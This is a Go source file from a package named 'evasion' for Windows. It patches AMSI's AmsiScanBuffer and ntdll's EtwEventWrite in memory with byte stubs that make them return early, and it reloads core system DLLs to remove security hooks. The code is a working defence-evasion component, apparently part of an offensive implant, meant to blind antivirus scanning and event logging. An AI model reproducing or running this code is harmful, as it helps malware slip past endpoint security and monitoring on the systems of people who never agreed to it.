package evasion


import (
	"fmt"
	"unsafe"

	"log"

	"golang.org/x/sys/windows"
)

func PatchAMSI() error {
	amsi, err := windows.LoadDLL("amsi.dll")
	if err != nil {
		return nil
	}
	defer amsi.Release()

	proc, err := amsi.FindProc("AmsiScanBuffer")
	if err != nil {
		return fmt.Errorf("AmsiScanBuffer not found: %w", err)
	}

	patch := []byte{
		0xB8, 0x57, 0x00, 0x07, 0x80,
		0xC3,
	}

	return patchMemory(proc.Addr(), patch)
}

func PatchETW() error {
	ntdll, err := windows.LoadDLL("ntdll.dll")
	if err != nil {
		return fmt.Errorf("failed to load ntdll: %w", err)
	}
	defer ntdll.Release()

	proc, err := ntdll.FindProc("EtwEventWrite")
	if err != nil {
		return fmt.Errorf("EtwEventWrite not found: %w", err)
	}

	patch := []byte{
		0x33, 0xC0,
		0xC2, 0x14, 0x00,
	}

	return patchMemory(proc.Addr(), patch)
}

func PatchAll() {
	log.Println("[evasion] Applying AMSI patch...")
	if err := PatchAMSI(); err != nil {
		log.Printf("[evasion] AMSI patch failed: %v\n", err)
	}

	log.Println("[evasion] Applying ETW patch...")
	if err := PatchETW(); err != nil {
		log.Printf("[evasion] ETW patch failed: %v\n", err)
	}

	for _, dll := range []string{
		`C:\Windows\System32\ntdll.dll`,
		`C:\Windows\System32\kernel32.dll`,
		`C:\Windows\System32\kernelbase.dll`,
	} {
		log.Printf("[evasion] Refreshing %s...\n", dll)
		if err := RefreshPE(dll); err != nil {
			log.Printf("[evasion] Refresh failed for %s: %v\n", dll, err)
		}
	}
}

func patchMemory(addr uintptr, patch []byte) error {
	var oldProtect uint32

	err := windows.VirtualProtect(addr, uintptr(len(patch)),
		windows.PAGE_EXECUTE_READWRITE, &oldProtect)
	if err != nil {
		return fmt.Errorf("VirtualProtect RWX failed: %w", err)
	}

	mem := unsafe.Slice((*byte)(unsafe.Pointer(addr)), len(patch))
	copy(mem, patch)

	err = windows.VirtualProtect(addr, uintptr(len(patch)), oldProtect, &oldProtect)
	if err != nil {
		return fmt.Errorf("VirtualProtect restore failed: %w", err)
	}

	return nil
}
